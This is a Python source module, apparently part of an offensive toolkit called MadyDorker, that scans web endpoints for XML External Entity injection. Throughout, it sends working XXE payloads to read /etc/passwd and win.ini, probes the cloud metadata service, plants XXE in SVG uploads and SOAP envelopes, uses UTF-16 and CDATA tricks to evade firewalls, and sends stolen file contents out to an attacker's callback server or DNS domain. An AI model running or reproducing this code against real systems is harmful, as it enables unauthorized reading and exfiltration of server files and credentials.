"""
MadyDorker v7.1 — XXE (XML External Entity) Injection Scanner

Tests for:
- Classic XXE (file read via ENTITY)
- Blind XXE (OOB exfiltration via HTTP/DNS)
- Parameter entity injection
- XXE via file upload (SVG, DOCX, XLSX)
- XXE in SOAP endpoints
- XXE in Content-Type override (JSON → XML)
- WAF bypass: UTF-7, UTF-16 encoded XML declarations
- WAF bypass: CDATA sections
- XInclude injection
- OOB callback integration
"""

import asyncio
import aiohttp
import codecs
import logging
import re
import uuid
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse

logger = logging.getLogger("madydorker.xxe")


@dataclass
class XXEResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    payload_used: str = ""
    exfiltrated: str = ""
    confidence: float = 0.0
    injection_point: str = ""  # body, upload, content-type


class XXEScanner:
    """XML External Entity injection scanner."""

    # Canary strings to detect in responses
    LINUX_CANARIES = [
        "root:x:0:0",       # /etc/passwd
        "daemon:x:",
        "www-data:",
        "nobody:",
    ]
    WINDOWS_CANARIES = [
        "[extensions]",      # win.ini
        "[fonts]",
        "for 16-bit app support",
        "[boot loader]",     # boot.ini
    ]

    # Classic XXE payloads
    XXE_PAYLOADS = [
        # Linux file read
        {
            "name": "etc_passwd",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            "canaries": LINUX_CANARIES,
        },
        # Windows file read  
        {
            "name": "win_ini",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root><data>&xxe;</data></root>',
            "canaries": WINDOWS_CANARIES,
        },
        # Parameter entity (may bypass some parsers)
        {
            "name": "param_entity",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"><!ENTITY data "%xxe;">]><root><data>&data;</data></root>',
            "canaries": LINUX_CANARIES,
        },
        # PHP filter (base64 encode to avoid XML parse errors)
        {
            "name": "php_filter",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><root><data>&xxe;</data></root>',
            "canaries": [],  # Will be base64 encoded
        },
        # SSRF probe (internal network)
        {
            "name": "ssrf_probe",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root><data>&xxe;</data></root>',
            "canaries": ["ami-id", "instance-id", "iam"],
        },
    ]

    # Content types that accept XML
    XML_CONTENT_TYPES = [
        "application/xml",
        "text/xml", 
        "application/soap+xml",
        "application/xhtml+xml",
    ]

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None,
                 oob_callback_url: str = None, oob_callback_domain: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy
        self.oob_callback_url = oob_callback_url  # e.g. http://our-server:8888
        self.oob_callback_domain = oob_callback_domain  # e.g. xxe.ourdomain.com

    async def scan(self, url: str, session: aiohttp.ClientSession) -> List[XXEResult]:
        """Run all XXE tests against a URL."""
        results = []

        # Test 1: Direct XML POST
        for payload_info in self.XXE_PAYLOADS:
            result = await self._test_xml_post(url, session, payload_info)
            if result and result.vulnerable:
                results.append(result)
                break  # Found XXE, no need to test more

        # Test 2: Content-Type override (send XML where JSON expected)
        if not results:
            ct_result = await self._test_content_type_override(url, session)
            if ct_result and ct_result.vulnerable:
                results.append(ct_result)

        # Test 3: SOAP envelope XXE
        if not results:
            soap_result = await self._test_soap_xxe(url, session)
            if soap_result and soap_result.vulnerable:
                results.append(soap_result)

        # Test 4: SVG upload XXE
        svg_result = await self._test_svg_xxe(url, session)
        if svg_result and svg_result.vulnerable:
            results.append(svg_result)

        # Test 5: WAF bypass — UTF-16, CDATA, XInclude encoded payloads
        if not results:
            bypass_results = await self._test_waf_bypass_payloads(url, session)
            results.extend(bypass_results)

        # Test 6: Blind/OOB XXE via external DTD
        if not results and (self.oob_callback_url or self.oob_callback_domain):
            blind_results = await self._test_blind_oob_xxe(url, session)
            results.extend(blind_results)

        # Test 7: XInclude injection (no DOCTYPE control needed)
        if not results:
            xi_result = await self._test_xinclude(url, session)
            if xi_result and xi_result.vulnerable:
                results.append(xi_result)

        return results

    async def _test_xml_post(self, url: str, session: aiohttp.ClientSession,
                              payload_info: dict) -> Optional[XXEResult]:
        """Test XXE via direct XML POST body."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/xml",
            "Accept": "*/*",
        }

        try:
            async with self.semaphore:
                async with session.post(
                    url, data=payload_info["xml"], headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")

            # Check for canary strings
            for canary in payload_info.get("canaries", []):
                if canary in body:
                    return XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"XXE ({payload_info['name']})",
                        payload_used=payload_info["xml"][:200],
                        exfiltrated=body[:500],
                        confidence=0.95,
                        injection_point="body",
                    )

            # Check for base64 encoded response (php_filter)
            if payload_info["name"] == "php_filter":
                import base64
                # Look for base64 content in response
                b64_match = re.search(r'[A-Za-z0-9+/]{40,}={0,2}', body)
                if b64_match:
                    try:
                        decoded = base64.b64decode(b64_match.group()).decode('utf-8', errors='ignore')
                        for canary in self.LINUX_CANARIES:
                            if canary in decoded:
                                return XXEResult(
                                    url=url,
                                    vulnerable=True,
                                    technique="XXE (php_filter_b64)",
                                    payload_used=payload_info["xml"][:200],
                                    exfiltrated=decoded[:500],
                                    confidence=0.95,
                                    injection_point="body",
                                )
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass

            # Check for XML parse errors (indicates XML processing even if no file read)
            xml_error_patterns = [
                r"XML\s+pars(?:ing|er)\s+error",
                r"DOMDocument",
                r"simplexml_load",
                r"SAXParseException",
                r"ENTITY.*not.*allowed",
                r"DOCTYPE.*not.*allowed",
            ]
            for pattern in xml_error_patterns:
                if re.search(pattern, body, re.I):
                    return XXEResult(
                        url=url,
                        vulnerable=False,  # Processing XML but ENTITY blocked
                        technique=f"XXE-possible ({payload_info['name']})",
                        confidence=0.40,
                        injection_point="body",
                    )

        except asyncio.TimeoutError as _exc:
            logger.trace(f"Suppressed asyncio.TimeoutError: {_exc}")
            pass
        except Exception as e:
            logger.debug(f"XXE test error: {e}")

        return None

    async def _test_content_type_override(self, url: str,
                                           session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE by changing Content-Type from JSON to XML."""
        xml_body = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<root><username>&xxe;</username><password>test</password></root>'
        )
        
        for ct in self.XML_CONTENT_TYPES:
            headers = {
                "User-Agent": self.user_agent,
                "Content-Type": ct,
                "Accept": "*/*",
            }
            try:
                async with self.semaphore:
                    async with session.post(
                        url, data=xml_body, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout)
                    ) as resp:
                        body = await resp.text(errors="ignore")

                for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                    if canary in body:
                        return XXEResult(
                            url=url,
                            vulnerable=True,
                            technique=f"XXE (content-type override: {ct})",
                            payload_used=xml_body[:200],
                            exfiltrated=body[:500],
                            confidence=0.90,
                            injection_point="content-type",
                        )
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        return None

    async def _test_soap_xxe(self, url: str,
                              session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE via SOAP envelope wrapping.
        
        Many SOAP endpoints parse the body as XML but only accept properly
        formed SOAP envelopes. This wraps XXE payloads inside <soap:Envelope>
        and <soap:Body> tags to bypass endpoints that reject raw XML.
        """
        soap_payloads = [
            # SOAP 1.1 envelope with XXE file read
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                '<soap:Header/>'
                '<soap:Body><data>&xxe;</data></soap:Body>'
                '</soap:Envelope>',
                "text/xml; charset=utf-8",
                "SOAP 1.1 file read",
            ),
            # SOAP 1.2 envelope with XXE file read
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
                '<soap:Header/>'
                '<soap:Body><data>&xxe;</data></soap:Body>'
                '</soap:Envelope>',
                "application/soap+xml; charset=utf-8",
                "SOAP 1.2 file read",
            ),
            # SOAP 1.1 with Windows target
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
                '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                '<soap:Header/>'
                '<soap:Body><data>&xxe;</data></soap:Body>'
                '</soap:Envelope>',
                "text/xml; charset=utf-8",
                "SOAP 1.1 win.ini read",
            ),
            # SOAP 1.2 with parameter entity for blind exfil
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname">'
                '<!ENTITY data "&xxe;">]>'
                '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
                '<soap:Header/>'
                '<soap:Body><data>&data;</data></soap:Body>'
                '</soap:Envelope>',
                "application/soap+xml; charset=utf-8",
                "SOAP 1.2 parameter entity",
            ),
        ]

        # Also try SOAPAction header which some endpoints require
        soap_actions = ["", "urn:test", "http://tempuri.org/test"]

        for payload_xml, content_type, desc in soap_payloads:
            for soap_action in soap_actions:
                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": content_type,
                    "Accept": "*/*",
                }
                if soap_action:
                    headers["SOAPAction"] = soap_action

                try:
                    async with self.semaphore:
                        async with session.post(
                            url, data=payload_xml, headers=headers,
                            ssl=False, allow_redirects=True, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=self.timeout)
                        ) as resp:
                            body = await resp.text(errors="ignore")

                    for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                        if canary in body:
                            return XXEResult(
                                url=url,
                                vulnerable=True,
                                technique=f"XXE (SOAP envelope: {desc})",
                                payload_used=payload_xml[:250],
                                exfiltrated=body[:500],
                                confidence=0.92,
                                injection_point="soap-body",
                            )
                except Exception as _exc:
                    logger.debug(f"SOAP XXE test error: {_exc}")
                    continue

        return None

    async def _test_svg_xxe(self, url: str, session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE via SVG file upload (common in avatar/image upload endpoints)."""
        svg_xxe = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">'
            '<text x="10" y="50">&xxe;</text></svg>'
        )

        # Look for upload-like endpoints
        parsed = urlparse(url)
        upload_paths = ["/upload", "/avatar", "/image", "/file", "/media"]
        
        if not any(p in parsed.path.lower() for p in upload_paths):
            return None

        headers = {
            "User-Agent": self.user_agent,
        }

        try:
            form = aiohttp.FormData()
            form.add_field('file', svg_xxe.encode(), 
                          filename='test.svg',
                          content_type='image/svg+xml')
            
            async with self.semaphore:
                async with session.post(
                    url, data=form, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")

            for canary in self.LINUX_CANARIES:
                if canary in body:
                    return XXEResult(
                        url=url,
                        vulnerable=True,
                        technique="XXE (SVG upload)",
                        payload_used="SVG with ENTITY",
                        exfiltrated=body[:500],
                        confidence=0.90,
                        injection_point="upload",
                    )
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: WAF BYPASS PAYLOADS
    # ═══════════════════════════════════════════════════════════════

    def _encode_utf16(self, xml_str: str) -> bytes:
        """Encode XML payload as UTF-16 to bypass WAF string matching."""
        # Replace encoding declaration
        xml_str = xml_str.replace('encoding="UTF-8"', 'encoding="UTF-16"')
        return xml_str.encode("utf-16")

    def _encode_utf7(self, xml_str: str) -> bytes:
        """Encode XML payload as UTF-7 — many WAFs can't parse this encoding."""
        xml_str = xml_str.replace('encoding="UTF-8"', 'encoding="UTF-7"')
        # UTF-7 is not directly available via codecs in all envs, use a partial approach:
        # Replace critical chars that WAFs look for with UTF-7 sequences
        try:
            return xml_str.encode("utf-7")
        except (LookupError, UnicodeEncodeError):
            # Fallback: just send as-is with the encoding declaration changed
            return xml_str.encode("ascii", errors="ignore")

    def _wrap_cdata(self, entity_value: str) -> str:
        """Wrap entity reference in CDATA to bypass WAF pattern matching."""
        # CDATA sections: WAFs look for "file://" but CDATA split can evade
        return f'<![CDATA[{entity_value}]]>'

    WAF_BYPASS_PAYLOADS = [
        # UTF-16 encoded XXE
        {
            "name": "utf16_xxe",
            "xml": '<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            "encoding": "utf-16",
            "canaries": ["root:x:0:0", "daemon:x:", "www-data:"],
        },
        # CDATA obfuscation — split SYSTEM keyword
        {
            "name": "cdata_split",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY start "<![CDATA["><!ENTITY end "]]>"><!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&start;&xxe;&end;</data></root>',
            "encoding": "utf-8",
            "canaries": ["root:x:0:0", "daemon:x:"],
        },
        # Null byte injection in entity name to break WAF regex
        {
            "name": "entity_obfuscation",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE data [<!ELEMENT data ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>',
            "encoding": "utf-8",
            "canaries": ["root:x:0:0", "daemon:x:"],
        },
        # Parameter entity with external DTD ref (bypasses ENTITY keyword blocks)
        {
            "name": "param_entity_bypass",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY % sp SYSTEM "file:///etc/passwd">%sp;]><foo>test</foo>',
            "encoding": "utf-8",
            "canaries": ["root:x:0:0"],
        },
    ]

    async def _test_waf_bypass_payloads(
        self, url: str, session: aiohttp.ClientSession
    ) -> List[XXEResult]:
        """Test XXE with WAF-evading encodings (UTF-16, UTF-7, CDATA)."""
        results = []

        for bp in self.WAF_BYPASS_PAYLOADS:
            try:
                encoding = bp["encoding"]
                if encoding == "utf-16":
                    data = self._encode_utf16(bp["xml"])
                    ct = "application/xml; charset=utf-16"
                elif encoding == "utf-7":
                    data = self._encode_utf7(bp["xml"])
                    ct = "application/xml; charset=utf-7"
                else:
                    data = bp["xml"].encode("utf-8")
                    ct = "application/xml"

                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": ct,
                    "Accept": "*/*",
                }

                async with self.semaphore:
                    async with session.post(
                        url, data=data, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        body = await resp.text(errors="ignore")

                for canary in bp.get("canaries", []):
                    if canary in body:
                        results.append(XXEResult(
                            url=url,
                            vulnerable=True,
                            technique=f"XXE WAF-bypass ({bp['name']})",
                            payload_used=bp["xml"][:200],
                            exfiltrated=body[:500],
                            confidence=0.90,
                            injection_point="body",
                        ))
                        break
            except Exception as e:
                logger.debug(f"WAF bypass XXE test error ({bp['name']}): {e}")

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: BLIND/OOB XXE
    # ═══════════════════════════════════════════════════════════════

    async def _test_blind_oob_xxe(
        self, url: str, session: aiohttp.ClientSession
    ) -> List[XXEResult]:
        """Test blind XXE via OOB (out-of-band) HTTP/DNS callbacks.
        
        Uses external DTD hosted at our callback URL to exfiltrate data.
        The parser fetches our DTD → reads a local file → sends it to our callback.
        """
        results = []
        token = uuid.uuid4().hex[:12]

        cb_url = self.oob_callback_url or ""
        cb_domain = self.oob_callback_domain or ""

        # Payload 1: Blind OOB via parameter entity + external DTD (HTTP)
        if cb_url:
            dtd_url = f"{cb_url}/xxe/{token}.dtd"
            blind_payloads = [
                # External DTD reference — the DTD on our server would contain:
                # <!ENTITY % file SYSTEM "file:///etc/passwd">
                # <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://cb/?d=%file;'>">
                # %eval; %exfil;
                (
                    "blind_oob_http",
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{dtd_url}">%xxe;]>'
                    f'<root>test</root>',
                ),
                # Variation: direct parameter entity exfil
                (
                    "blind_param_entity",
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo ['
                    f'<!ENTITY % file SYSTEM "file:///etc/passwd">'
                    f'<!ENTITY % dtd SYSTEM "{dtd_url}">'
                    f'%dtd;]>'
                    f'<root>test</root>',
                ),
            ]
        elif cb_domain:
            blind_payloads = [
                # DNS-based OOB: trigger DNS lookup with data in subdomain
                (
                    "blind_oob_dns",
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo ['
                    f'<!ENTITY % file SYSTEM "file:///etc/hostname">'
                    f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM '
                    f"'http://%file;.{token}.{cb_domain}/x'>" f'">'
                    f'%eval;%exfil;]>'
                    f'<root>test</root>',
                ),
            ]
        else:
            return results

        for name, payload in blind_payloads:
            try:
                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": "application/xml",
                }
                async with self.semaphore:
                    async with session.post(
                        url, data=payload.encode(), headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        status = resp.status
                        body = await resp.text(errors="ignore")

                # For blind XXE we can't confirm from response alone;
                # but if we don't get an error blocking DTDs, it's a signal
                dtd_blocked = any(
                    kw in body.lower()
                    for kw in ["doctype", "entity", "not allowed", "disallowed", "forbidden"]
                )
                if not dtd_blocked and status < 500:
                    results.append(XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"Blind XXE ({name})",
                        payload_used=payload[:200],
                        exfiltrated=f"OOB token={token} — check callback server",
                        confidence=0.60,  # Blind = lower confidence until callback confirms
                        injection_point="body",
                    ))
                    logger.info(f"Blind XXE sent: token={token} target={url}")
                    break  # One is enough to trigger

            except Exception as e:
                logger.debug(f"Blind XXE test error ({name}): {e}")

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: XINCLUDE INJECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_xinclude(
        self, url: str, session: aiohttp.ClientSession
    ) -> Optional[XXEResult]:
        """Test XInclude injection — doesn't require DOCTYPE control.
        
        Useful when the app embeds user input into an existing XML doc
        but we can't control the DOCTYPE declaration.
        """
        xinclude_payloads = [
            (
                "xinclude_text",
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                '<xi:include parse="text" href="file:///etc/passwd"/></foo>',
            ),
            (
                "xinclude_xml",
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                '<xi:include href="file:///etc/passwd"/></foo>',
            ),
            # XInclude with fallback (some parsers only process with fallback)
            (
                "xinclude_fallback",
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                '<xi:include href="file:///etc/passwd">'
                '<xi:fallback>FILENOTFOUND</xi:fallback></xi:include></foo>',
            ),
        ]

        for name, payload in xinclude_payloads:
            for ct in ["application/xml", "text/xml"]:
                try:
                    headers = {
                        "User-Agent": self.user_agent,
                        "Content-Type": ct,
                    }
                    async with self.semaphore:
                        async with session.post(
                            url, data=payload.encode(), headers=headers,
                            ssl=False, allow_redirects=True, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as resp:
                            body = await resp.text(errors="ignore")

                    for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                        if canary in body:
                            return XXEResult(
                                url=url,
                                vulnerable=True,
                                technique=f"XInclude ({name})",
                                payload_used=payload[:200],
                                exfiltrated=body[:500],
                                confidence=0.90,
                                injection_point="body",
                            )
                except Exception as e:
                    logger.debug(f"XInclude test error ({name}): {e}")

        return None
